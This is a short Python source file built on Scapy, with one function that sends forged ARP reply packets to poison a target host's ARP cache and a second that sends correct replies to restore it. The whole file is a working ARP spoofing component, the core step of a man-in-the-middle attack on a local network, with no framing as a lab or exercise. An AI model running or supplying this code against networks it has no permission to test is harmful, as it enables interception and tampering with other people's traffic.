from scapy.all import ARP, Ether, sendp, conf


def spoof(target_ip: str, target_mac: str, spoof_ip: str):
	ether = Ether(dst=target_mac)
	arp = ARP(
		op=2,
		pdst=target_ip,
		hwdst=target_mac,
		psrc=spoof_ip
	)
	packet = ether / arp
	sendp(packet, iface=conf.iface, verbose=False)


def restore(target_ip: str, target_mac: str, real_ip: str, real_mac: str):
	ether = Ether(dst=target_mac)
	arp = ARP(
		op=2,
		pdst=target_ip,
		hwdst=target_mac,
		psrc=real_ip,
		hwsrc=real_mac
	)
	packet = ether / arp
	sendp(packet, iface=conf.iface, count=5, verbose=False)
